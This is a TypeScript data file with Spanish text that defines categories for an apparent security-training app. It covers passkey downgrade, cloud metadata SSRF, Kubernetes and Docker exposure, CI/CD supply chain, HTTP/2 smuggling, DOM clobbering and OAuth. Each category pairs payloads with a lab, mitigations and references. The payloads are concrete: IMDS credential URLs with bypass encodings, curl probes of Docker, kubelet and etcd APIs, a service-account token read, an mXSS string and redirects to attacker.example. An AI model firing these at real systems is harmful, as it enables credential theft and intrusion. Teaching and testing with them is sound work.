import type { PayloadCategory } from "./attack-payloads"

// ============================================================================
//  Web moderna 2026 — autenticación (Passkeys/WebAuthn), cloud/contenedores,
//  supply-chain/CI-CD, HTTP/2-3 smuggling, DOM clobbering y OAuth moderno.
//  Contenido educativo con laboratorio reproducible y mitigaciones.
// ============================================================================

const AUTH_COLOR = "bg-emerald-500/10 text-emerald-400 border-emerald-500/20"
const CLOUD_COLOR = "bg-amber-500/10 text-amber-400 border-amber-500/20"
const SUPPLY_COLOR = "bg-lime-500/10 text-lime-400 border-lime-500/20"

// ─── Passkeys / WebAuthn / FIDO2 ────────────────────────────────────────────
export const passkeyWebauthn: PayloadCategory = {
  title: "Passkeys / WebAuthn — Downgrade & Recovery",
  description:
    "Las passkeys resisten phishing a nivel de protocolo; los ataques reales atacan el fallback y la recuperación de cuenta. Técnicas de evaluación (no exploit).",
  tag: "Passkeys / WebAuthn",
  tagColor: AUTH_COLOR,
  payloads: [
    "Downgrade: el sitio ofrece 'usar contraseña' si la passkey 'falla' -> probar si existe fallback débil.",
    "Fake error: 'Tu entorno no soporta passkeys, introduce tu contraseña' (proxy AiTM fuerza fallback).",
    "Recovery abuse: ¿se puede resetear con SMS/email OTP y saltarse la passkey? (punto débil habitual).",
    "AiTM relay: comprobar que el RP rechaza aserciones generadas en el dominio del proxy (origin/rpId).",
    "Origin/rpId check: enviar una aserción con rpId que no coincide con el origin -> debe fallar.",
    "Cross-device (hybrid/caBLE): probar si se puede iniciar sesión sin proximidad Bluetooth real.",
    "Synced vs device-bound: ¿la cuenta permite passkeys sincronizadas donde se requiere alta seguridad?",
    "Enumeración: ¿la API de login revela si un usuario tiene passkeys registradas?",
    "Autofill/conditional UI: comprobar fugas de credenciales por mediación silenciosa mal configurada.",
    "Mixto: con passkey activa pero contraseña aún válida, el atacante ignora la passkey y usa la contraseña.",
  ],
  lab:
    "Usa una relying party de laboratorio (p. ej. webauthn.io o un demo local) con credenciales ficticias. Registra una passkey y prueba: (1) que una aserción con origin/rpId incorrecto se rechaza; (2) si existe un flujo de recuperación/fallback más débil. No ataques cuentas reales.",
  mitigation:
    "Elimina o endurece los fallbacks débiles (SMS/OTP/contraseña); verifica estrictamente origin y rpId; endurece la recuperación de cuenta (es el eslabón más débil); prefiere passkeys device-bound para alta seguridad; evita enumeración de usuarios; registra/alerta intentos de downgrade.",
  references: [
    { label: "W3C — Web Authentication (WebAuthn) Level 3", url: "https://www.w3.org/TR/webauthn-3/" },
    { label: "FIDO Alliance", url: "https://fidoalliance.org/" },
    { label: "NCSC — FIDO2 vs traditional credentials (2026)", url: "https://www.ncsc.gov.uk/" },
    { label: "Netcraft — Phishing after passkeys", url: "https://netcraft.com/blog/phishing-after-passkeys-what-attacks-to-expect" },
  ],
}

// ─── Cloud — SSRF a metadata (IMDS) ─────────────────────────────────────────
export const cloudMetadataSSRF: PayloadCategory = {
  title: "Cloud — SSRF a Metadata (IMDS)",
  description:
    "Cuando un SSRF alcanza el servicio de metadatos del proveedor cloud, puede robar credenciales temporales de la instancia. Endpoints estándar documentados.",
  tag: "Cloud / Container",
  tagColor: CLOUD_COLOR,
  payloads: [
    "AWS IMDSv1: http://169.254.169.254/latest/meta-data/",
    "AWS IAM creds: http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "AWS IMDSv2 (token): PUT http://169.254.169.254/latest/api/token  -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'",
    "AWS IMDSv2 (uso): GET /latest/meta-data/  -H 'X-aws-ec2-metadata-token: <token>'",
    "GCP: http://metadata.google.internal/computeMetadata/v1/  -H 'Metadata-Flavor: Google'",
    "GCP token: http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01  -H 'Metadata: true'",
    "Azure token: http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
    "Bypass por DNS/decimal: http://2852039166/  (= 169.254.169.254)",
    "Bypass IPv6/enclosed: http://[::ffff:169.254.169.254]/",
    "Redirect/gopher: usar un open-redirect o gopher:// para alcanzar 169.254.169.254 desde el SSRF.",
    "DigitalOcean: http://169.254.169.254/metadata/v1/  |  Alibaba: http://100.100.100.200/latest/meta-data/",
  ],
  lab:
    "Reproduce el patrón en un laboratorio: levanta un endpoint local que simule IMDS (un servidor que devuelva credenciales ficticias en /latest/meta-data/iam/...) y una app vulnerable a SSRF que lo consuma. Alternativa: labs de SSRF de PortSwigger. No consultes metadatos de cuentas cloud ajenas.",
  mitigation:
    "Exige IMDSv2 (hop-limit 1, sesión con token) y desactiva IMDSv1; segmenta egress; valida/allow-list de URLs y resuelve+bloquea rangos internos (169.254/16, metadata.google.internal); no sigas redirects a destinos internos; rota credenciales de instancia.",
  references: [
    { label: "OWASP — SSRF Prevention Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" },
    { label: "PortSwigger — SSRF labs", url: "https://portswigger.net/web-security/ssrf" },
  ],
}

// ─── Contenedores & Kubernetes ──────────────────────────────────────────────
export const containerK8s: PayloadCategory = {
  title: "Contenedores & Kubernetes — Exposición",
  description:
    "Exposición y escape en Docker/Kubernetes: sockets, API anónima, kubelet y Actuator. Para auditoría de clústeres propios/autorizados.",
  tag: "Cloud / Container",
  tagColor: CLOUD_COLOR,
  payloads: [
    "Docker socket expuesto: curl --unix-socket /var/run/docker.sock http://localhost/version",
    "Docker TCP sin TLS: curl http://TARGET:2375/version  (API Docker abierta -> control total del host)",
    "K8s API anónima: curl -k https://TARGET:6443/api/v1/namespaces/default/pods",
    "Kubelet read-only: curl -k https://TARGET:10250/pods  (si allowAnonymous)",
    "Kubelet exec: POST a /run/<ns>/<pod>/<container> con comando (si está mal protegido).",
    "etcd expuesto: ETCDCTL_API=3 etcdctl --endpoints=TARGET:2379 get / --prefix --keys-only",
    "Spring Boot Actuator: /actuator/env , /actuator/heapdump , /actuator/jolokia (fuga/ RCE).",
    "Montaje peligroso: contenedor con hostPath / o --privileged -> escape al host.",
    "Service account token: cat /var/run/secrets/kubernetes.io/serviceaccount/token (dentro de un pod).",
    "Metadata desde pod: curl http://169.254.169.254/ (si el pod alcanza IMDS del nodo).",
  ],
  lab:
    "Crea un clúster local (kind/minikube) o Docker local con datos ficticios. Expón deliberadamente la API/kubelet en un entorno aislado y practica la enumeración; prueba un pod con hostPath para entender el escape. Nunca contra infraestructura que no sea tuya.",
  mitigation:
    "No expongas el socket/API de Docker ni la API de K8s a la red; TLS + authn/authz (RBAC), desactiva acceso anónimo del kubelet; evita `--privileged`/hostPath; usa Pod Security Admission, políticas de red y mínimos tokens de service account; restringe Actuator y IMDS desde pods.",
  references: [
    { label: "Kubernetes — Securing a Cluster", url: "https://kubernetes.io/docs/tasks/administer-cluster/securing-a-cluster/" },
    { label: "CIS Kubernetes Benchmark", url: "https://www.cisecurity.org/benchmark/kubernetes" },
  ],
}

// ─── Supply chain / CI-CD ───────────────────────────────────────────────────
export const supplyChainCICD: PayloadCategory = {
  title: "Supply Chain / CI-CD",
  description:
    "Fallos de cadena de suministro (3º en OWASP Top 10 web 2025): dependency confusion, typosquatting y CI/CD inseguro ('pwn requests').",
  tag: "Supply Chain",
  tagColor: SUPPLY_COLOR,
  payloads: [
    "Dependency confusion: publicar un paquete interno 'acme-internal-utils' en el registro público con versión mayor.",
    "Typosquatting: 'reqeusts', 'expresss', 'lodahs' — nombres parecidos a paquetes populares.",
    "npm install scripts: 'preinstall'/'postinstall' que ejecutan código al instalar (revisar antes).",
    "GitHub Actions 'pwn request': pull_request_target + checkout del PR + ejecución de código del fork.",
    "Secrets en workflow: ${{ secrets.X }} expuestos a un step que un atacante puede influir.",
    "Unpinned actions: usar 'actions/checkout@v4' sin pin a SHA -> riesgo de tag móvil/compromiso.",
    "Poisoned pipeline (PPE): modificar el build para inyectar artefactos maliciosos.",
    "Self-hosted runner expuesto a repos públicos -> ejecución de código de terceros.",
    "Cache poisoning de CI: envenenar la caché de dependencias compartida entre jobs.",
    "Lockfile injection: alterar package-lock/pnpm-lock para apuntar a un tarball malicioso.",
  ],
  lab:
    "Crea un repo de laboratorio con un workflow que use pull_request_target y comprueba, desde un fork de prueba tuyo, qué secretos/permap quedan expuestos. Publica un paquete 'interno' ficticio en un registro privado de pruebas (Verdaccio local) para entender dependency confusion. Todo con cuentas/datos propios.",
  mitigation:
    "Fija dependencias (y actions a SHA); usa scopes/registros privados y verificación de origen; evita pull_request_target con checkout de código no confiable; mínimos permisos de GITHUB_TOKEN; aísla runners; firma artefactos (SLSA/Sigstore) y revisa install scripts.",
  references: [
    { label: "OWASP Top 10 2025 — A03 Supply Chain Failures", url: "https://owasp.org/Top10/" },
    { label: "GitHub — Security hardening for GitHub Actions", url: "https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions" },
    { label: "SLSA — Supply-chain Levels for Software Artifacts", url: "https://slsa.dev/" },
  ],
}

// ─── HTTP/2 & HTTP/3 request smuggling (tag existente "HTTP Smuggling") ──────
export const http2Smuggling: PayloadCategory = {
  title: "HTTP/2 & HTTP/3 — Request Smuggling",
  description:
    "Smuggling moderno sobre HTTP/2: downgrade a HTTP/1 en el back-end, H2.CL / H2.TE y request splitting por pseudo-headers mal validados.",
  tag: "HTTP Smuggling",
  tagColor: "bg-red-500/10 text-red-400 border-red-500/20",
  payloads: [
    "H2.CL: petición HTTP/2 con un Content-Length falso que el back-end HTTP/1 respeta tras el downgrade.",
    "H2.TE: inyectar Transfer-Encoding: chunked vía HTTP/2 hacia un back-end que hace downgrade.",
    "Request splitting por header injection: valor de header con \\r\\n que crea una 2ª petición.",
    "CRLF en pseudo-header :path o :authority (si el front-end no valida).",
    "Smuggling de :method/:scheme malformado para desincronizar front/back.",
    "0.CL desync (HTTP/1.1): back-end ignora CL en ciertos métodos -> desincronización.",
    "Client-side desync: respuesta envenenada que afecta a peticiones posteriores del mismo socket.",
    "Probar con 'HTTP Request Smuggler' (extensión de Burp) contra tu entorno de laboratorio.",
  ],
  lab:
    "Usa los labs gratuitos de 'HTTP request smuggling' y 'Advanced request smuggling' de PortSwigger Web Security Academy (incluyen escenarios HTTP/2). Reproduce H2.CL/H2.TE con la extensión HTTP Request Smuggler en tu propio entorno.",
  mitigation:
    "Usa HTTP/2 extremo a extremo (evita downgrade a HTTP/1 en el back-end); normaliza/valida cabeceras y pseudo-headers; rechaza Content-Length+Transfer-Encoding ambiguos; cierra conexiones ante desincronización; actualiza proxies/CDN.",
  references: [
    { label: "PortSwigger — HTTP request smuggling (HTTP/2)", url: "https://portswigger.net/web-security/request-smuggling/advanced" },
  ],
}

// ─── DOM Clobbering & Trusted Types (tag existente "XSS") ───────────────────
export const domClobbering: PayloadCategory = {
  title: "DOM Clobbering & Trusted Types",
  description:
    "Cuando no se puede inyectar script, se usa HTML para 'clobbering' de variables globales y para evadir sanitizadores; notas sobre Trusted Types.",
  tag: "XSS",
  tagColor: "bg-orange-500/10 text-orange-400 border-orange-500/20",
  payloads: [
    "<a id=\"config\"><a id=\"config\" name=\"url\" href=\"https://attacker.example\">  (clobber window.config.url)",
    "<form id=\"x\"><input name=\"y\"></form>  -> x.y referencia el input (clobbering de propiedades).",
    "<img name=\"getElementById\">  -> clobber de document.getElementById en código frágil.",
    "<a id=\"defaultAvatar\" href=\"cid:... \">  para desviar una fuente de datos leída como global.",
    "<iframe name=\"self\">  / <embed name=\"top\">  para confundir referencias de navegación.",
    "DOM-based sink: location.hash -> element.innerHTML (sin sanear) => XSS clásico DOM.",
    "Bypass de sanitizador por mutación (mXSS): <noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
    "Trusted Types bypass: buscar sinks sin política o una política por defecto demasiado permisiva.",
  ],
  lab:
    "Crea una página de laboratorio que lea una 'config' global desde el DOM y renderice valores en un sink inseguro. Reproduce el clobbering y luego aplica DOMPurify + Trusted Types para ver cómo se bloquea. Usa los labs 'DOM-based' de PortSwigger como complemento.",
  mitigation:
    "No confíes en variables globales derivadas del DOM; usa `document.getElementById` sobre objetos propios, no sobre window; sanea con DOMPurify; activa Trusted Types (require-trusted-types-for 'script') y CSP estricta; evita innerHTML con datos no confiables.",
  references: [
    { label: "OWASP — DOM Clobbering Prevention", url: "https://cheatsheetseries.owasp.org/cheatsheets/DOM_Clobbering_Prevention_Cheat_Sheet.html" },
    { label: "W3C — Trusted Types", url: "https://www.w3.org/TR/trusted-types/" },
  ],
}

// ─── OAuth 2.1 moderno (tag existente "OAuth") ──────────────────────────────
export const oauthModern: PayloadCategory = {
  title: "OAuth 2.1 — Device Code & PKCE",
  description:
    "Ataques modernos de OAuth/OIDC: device-code phishing, PKCE downgrade, redirect_uri laxo y robo de código de autorización.",
  tag: "OAuth",
  tagColor: "bg-blue-500/10 text-blue-400 border-blue-500/20",
  payloads: [
    "Device code phishing: iniciar device flow y enviar a la víctima el user_code para que lo apruebe.",
    "PKCE downgrade: forzar 'plain' en code_challenge_method si el server lo acepta.",
    "redirect_uri laxo: ?redirect_uri=https://attacker.example (si el matching no es exacto).",
    "redirect_uri path traversal: https://app.example/callback/../../attacker (normalización débil).",
    "Open redirect encadenado en el redirect_uri para exfiltrar el 'code'.",
    "State ausente/no validado -> CSRF en el callback de OAuth.",
    "Mix-up attack: respuesta de un IdP honesto usada contra otro IdP (sin iss validado).",
    "Robo de token por referrer / historial si el access_token viaja en la URL (implicit, legacy).",
    "Scope upgrade: pedir scopes amplios y ver si el consentimiento no los limita.",
  ],
  lab:
    "Monta un IdP de laboratorio (p. ej. Keycloak local) con un cliente de pruebas. Reproduce device-code phishing entre dos pestañas tuyas, prueba redirect_uri no exactos y la falta de 'state'. Usa cuentas ficticias en tu propio IdP.",
  mitigation:
    "Exige PKCE S256 (rechaza plain); matching EXACTO de redirect_uri; valida state y nonce; vincula el 'code' al cliente; valida iss (mix-up); limita y confirma scopes; para device flow, muestra claramente qué se aprueba y acorta expiración.",
  references: [
    { label: "OAuth 2.0 Security Best Current Practice (RFC 9700)", url: "https://datatracker.ietf.org/doc/html/rfc9700" },
    { label: "OAuth 2.1 (draft)", url: "https://oauth.net/2.1/" },
  ],
}

export const modernWebCategories: PayloadCategory[] = [
  passkeyWebauthn,
  cloudMetadataSSRF,
  containerK8s,
  supplyChainCICD,
  http2Smuggling,
  domClobbering,
  oauthModern,
]
